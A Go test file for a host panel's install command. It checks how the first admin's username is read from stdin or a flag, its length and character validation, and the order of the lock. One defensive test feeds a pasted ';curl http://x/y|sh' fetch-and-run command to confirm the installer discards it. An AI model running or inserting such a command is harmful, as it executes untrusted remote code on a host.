//go:build linux

package hostcli

import (
	"bytes"
	"context"
	"io"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/Kup1ng/CtrlZ-Panel/internal/hostcheck"
	"github.com/Kup1ng/CtrlZ-Panel/internal/hostops"
)

// The first admin's username at install (p7-admin-ops 10.10.1 item 1, 10.10.4 item 3 Install). A run that gets past the name reaches
// hostops.Install, which ends at once with "the root file is not readable" (the file named by --root does not exist): so exit 1 and that
// line mean the name was accepted, and exit 2 means it was refused before step 1 and the lock.

type watchedReader struct {
	r    io.Reader
	read int
}

func (w *watchedReader) Read(p []byte) (int, error) {
	n, err := w.r.Read(p)
	w.read += n
	return n, err
}

type installRig struct {
	t      *testing.T
	dir    string
	facts  hostcheck.Facts
	stdout bytes.Buffer
	stderr bytes.Buffer
	// installer replaces hostops.Install when a test gives one.
	installer func(context.Context, hostops.InstallConfig, hostops.InstallEnv) int
}

func newInstallRig(t *testing.T) *installRig {
	return &installRig{t: t, dir: t.TempDir(), facts: hostcheck.Facts{Euid: 0, OSRelease: "ID=ubuntu\nVERSION_ID=\"24.04\"\n", Arch: "amd64", PID1: "systemd"}}
}

func (r *installRig) lock() string { return filepath.Join(r.dir, "lock") }

func (r *installRig) run(stdin io.Reader, extra ...string) int {
	r.t.Helper()
	r.stdout.Reset()
	r.stderr.Reset()
	args := append([]string{"install", "--root", filepath.Join(r.dir, "no-root.json"), "--root-hash", "ab", "--hub-host", "hub.example.test"}, extra...)
	args = append(args, filepath.Join(r.dir, "panel.ctrlz"))
	return Run(context.Background(), args, Env{
		Stdin: stdin, Stdout: &r.stdout, Stderr: &r.stderr, Facts: func() hostcheck.Facts { return r.facts },
		LockPath: r.lock(), RestorePath: filepath.Join(r.dir, "restore.json"), LockWait: 150 * time.Millisecond,
		// The install asks about the host again, before it opens a file of the caller. Both questions get the same facts, so the host is the
		// one the case describes and not the one the test runs on (which is not root).
		Ops: hostops.InstallEnv{Run: &adminFake{}, Paths: hostops.InstallPaths{Opt: filepath.Join(r.dir, "opt"), Etc: filepath.Join(r.dir, "etc")},
			Facts: func(context.Context) (hostcheck.InstallFacts, error) {
				return hostcheck.InstallFacts{Basic: r.facts}, nil
			}},
		Installer: r.installer,
	})
}

const reached = "the root file is not readable"

func (r *installRig) accepted(code int) bool {
	return code == ExitFailed && strings.Contains(r.stdout.String(), reached)
}

func TestInstallTakesTheNameFromStdinInEveryShape(t *testing.T) {
	for _, in := range []string{"labadmin\n", "labadmin", "labadmin\r\n", " labadmin \n", "labadmin\nIGNORED\n"} {
		r := newInstallRig(t)
		code := r.run(strings.NewReader(in))
		if !r.accepted(code) {
			t.Errorf("%q: exit %d, stdout %q, stderr %q", in, code, r.stdout.String(), r.stderr.String())
		}
		if !strings.Contains(r.stderr.String(), "first admin's username: labadmin (use it to sign in; stop now with Ctrl-C if it is wrong)") {
			t.Errorf("%q: the name was not repeated: %q", in, r.stderr.String())
		}
	}
	// With the flag the line is absent, the prompt is not printed and stdin is never read.
	r := newInstallRig(t)
	w := &watchedReader{r: strings.NewReader("never read\n")}
	if code := r.run(w, "--admin-username", "labadmin"); !r.accepted(code) || w.read != 0 {
		t.Errorf("flag: exit %d, read %d, %q", code, w.read, r.stderr.String())
	}
	if strings.Contains(r.stderr.String(), "first admin's username") {
		t.Errorf("the name given by the flag was echoed or asked for: %q", r.stderr.String())
	}
	// A name that begins with - is a valid name.
	r = newInstallRig(t)
	if code := r.run(strings.NewReader(""), "--admin-username=-ops"); !r.accepted(code) {
		t.Errorf("-ops: exit %d %q", code, r.stderr.String())
	}
}

// 64 runes of U+1F600 are 256 bytes: the longest name. It is read whole with LF and with CR LF, and nothing longer is cut to a shorter one.
func TestInstallReadsTheLongestNameWholeAndNeverCutsALongerOne(t *testing.T) {
	longest := strings.Repeat("\U0001F600", 64)
	for _, in := range []string{longest + "\n", longest + "\r\n", longest} {
		r := newInstallRig(t)
		if code := r.run(strings.NewReader(in)); !r.accepted(code) {
			t.Errorf("%d bytes: exit %d, %q", len(in), code, r.stderr.String())
		}
	}
	for _, in := range []string{strings.Repeat("a", 257) + "\n", strings.Repeat("a", 300), strings.Repeat("a", 258) + "\n", strings.Repeat("\U0001F600", 65) + "\n"} {
		r := newInstallRig(t)
		if code := r.run(strings.NewReader(in)); code != ExitUsage {
			t.Errorf("%d bytes: exit %d, want 2", len(in), code)
		}
		if !strings.Contains(r.stderr.String(), "give --admin-username NAME (the first admin's username, at most 64 characters)") {
			t.Errorf("%d bytes: %q", len(in), r.stderr.String())
		}
		if _, err := os.Lstat(r.lock()); err == nil {
			t.Errorf("%d bytes: the lock file exists: the refusal came after the lock", len(in))
		}
	}
}

// AVS3-2: the tail of an over-long line is read and thrown away up to the first LF, so a paste is not left in the terminal for the
// operator's shell to run. What follows the LF is not consumed.
func TestInstallConsumesTheRestOfAnOverlongLine(t *testing.T) {
	r := newInstallRig(t)
	rest := strings.NewReader(strings.Repeat("a", 300) + ";curl http://x/y|sh\nX\n")
	w := &watchedReader{r: rest}
	if code := r.run(w); code != ExitUsage {
		t.Fatalf("exit %d", code)
	}
	left, _ := io.ReadAll(rest)
	if string(left) != "X\n" {
		t.Errorf("what is left on stdin: %q, want the line after the first LF only", left)
	}
}

func TestInstallRefusesEmptyOrBadNamesBeforeStep1(t *testing.T) {
	for _, c := range []struct {
		name  string
		stdin string
		flags []string
		want  string
	}{
		{"empty stdin", "", nil, "give --admin-username NAME"},
		{"an empty line", "\n", nil, "give --admin-username NAME"},
		{"only white space", "  \t \n", nil, "give --admin-username NAME"},
		{"an empty flag is an absent flag", "", []string{"--admin-username="}, "give --admin-username NAME"},
		{"a space inside", "lab admin\n", nil, "the username must be 1 to 64 characters with no spaces or control characters"},
		{"a flag with a space", "", []string{"--admin-username", "lab admin"}, "the username must be 1 to 64 characters with no spaces or control characters"},
		{"a control character", "lab\x01admin\n", nil, "the username must be 1 to 64 characters"},
		{"a bidi override", "lab\u202eadmin\n", nil, "the username must be 1 to 64 characters"},
		{"65 runes", strings.Repeat("a", 65) + "\n", nil, "the username must be 1 to 64 characters"},
	} {
		t.Run(c.name, func(t *testing.T) {
			r := newInstallRig(t)
			if code := r.run(strings.NewReader(c.stdin), c.flags...); code != ExitUsage {
				t.Fatalf("exit %d, %q", code, r.stderr.String())
			}
			if !strings.Contains(r.stderr.String(), c.want) {
				t.Errorf("stderr lacks %q: %q", c.want, r.stderr.String())
			}
			if _, err := os.Lstat(r.lock()); err == nil {
				t.Error("the lock file exists: the refusal came after the lock")
			}
			if strings.Contains(r.stdout.String(), reached) {
				t.Error("install went on")
			}
		})
	}
}

// A user who is not root gets the code of Basic and is never asked: the stdin canary is unread. --check and --restore never read stdin.
func TestInstallNeverReadsStdinForNonRootCheckOrRestore(t *testing.T) {
	r := newInstallRig(t)
	r.facts.Euid = 1000
	w := &watchedReader{r: strings.NewReader("labadmin\n")}
	if code := r.run(w); code != hostcheck.CodeNotRoot || w.read != 0 {
		t.Errorf("not root: exit %d, read %d", code, w.read)
	}
	if strings.Contains(r.stderr.String(), "first admin's username") {
		t.Errorf("a user who is not root was asked: %q", r.stderr.String())
	}
	for _, flag := range []string{"--check", "--restore"} {
		r := newInstallRig(t)
		w := &watchedReader{r: strings.NewReader("labadmin\n")}
		r.run(w, flag)
		if w.read != 0 {
			t.Errorf("%s read %d bytes of stdin", flag, w.read)
		}
		if strings.Contains(r.stderr.String(), "first admin's username") {
			t.Errorf("%s asked for the name: %q", flag, r.stderr.String())
		}
	}
}

// 10.10.4 item 3 Install: the name of the flag or of the prompt is what step 7 gets. The installer is replaced, so this asserts the config
// the command line made; that step 7 passes InstallConfig.AdminUsername to `admin-otp bootstrap` is hostops's own test.
func TestInstallHandsTheNameToTheInstall(t *testing.T) {
	longest := strings.Repeat("\U0001F600", 64)
	for _, c := range []struct {
		label, stdin string
		flags        []string
		want         string
	}{
		{"the flag", "not this one\n", []string{"--admin-username", "labadmin"}, "labadmin"},
		{"a name that begins with -", "", []string{"--admin-username=-ops"}, "-ops"},
		{"the prompt, outer white space", " labadmin \r\n", nil, "labadmin"},
		{"the prompt, no newline", "labadmin", nil, "labadmin"},
		{"the longest name", longest + "\r\n", nil, longest},
	} {
		t.Run(c.label, func(t *testing.T) {
			r := newInstallRig(t)
			var got []string
			r.installer = func(_ context.Context, cfg hostops.InstallConfig, _ hostops.InstallEnv) int {
				got = append(got, cfg.AdminUsername)
				return 0
			}
			if code := r.run(strings.NewReader(c.stdin), c.flags...); code != 0 {
				t.Fatalf("exit %d, %q", code, r.stderr.String())
			}
			if len(got) != 1 || got[0] != c.want {
				t.Errorf("the install got %q, want %q", got, c.want)
			}
		})
	}
}
